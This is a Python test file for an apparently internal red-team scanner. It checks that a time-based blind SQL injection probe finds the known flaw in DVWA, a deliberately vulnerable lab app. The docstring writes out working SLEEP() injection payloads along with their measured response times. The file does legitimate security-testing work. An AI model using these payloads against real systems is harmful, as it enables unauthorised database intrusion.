"""`sqli_time_blind` live, against DVWA's own SQL Injection page -- the first engine in this
codebase with a genuine live SLEEP() target (MariaDB; Juice Shop's SQLite has none, see
sqli_blind.py's own docstring). Confirmed by hand before writing this test (logged in,
security=low):

    ?id=1' AND SLEEP(3)-- -   -> curl time_total=3.00s
    ?id=1' AND SLEEP(0)-- -   -> curl time_total=0.002s

Real sleeps, so this test is slow on purpose (samples=2, delay=2s -> ~8s of real waiting). See
test_sqli_error_based_lab.py for how to run this from a container."""

import os

import pytest
from red.adapters.http import HttpTool
from red.domains.web import dvwa_auth, sqli_time_blind

DVWA = sqli_time_blind.DVWA_INTERNAL

pytestmark = [
    pytest.mark.lab,
    pytest.mark.slow,
    pytest.mark.skipif(os.environ.get("TRIAD_LAB") != "1", reason="needs the lab: set TRIAD_LAB=1"),
]


def test_time_blind_probe_finds_the_real_sqli_on_dvwa():
    with HttpTool("EXR-20261226-LAB") as http:
        assert dvwa_auth.login_and_set_security_low(http, DVWA), "DVWA login/security setup failed"
        finding = sqli_time_blind.run(http, base_url=DVWA, delay_seconds=2, samples=2)
    assert finding is not None, "the time-blind probe did not verify the known DVWA sqli"
    assert finding.candidate.cwe_id == "CWE-89"
    print(f"\nsqli_time_blind verdict={finding.verdict.value} title={finding.candidate.title!r}")
    print(f"observed: {finding.proof.observed}")
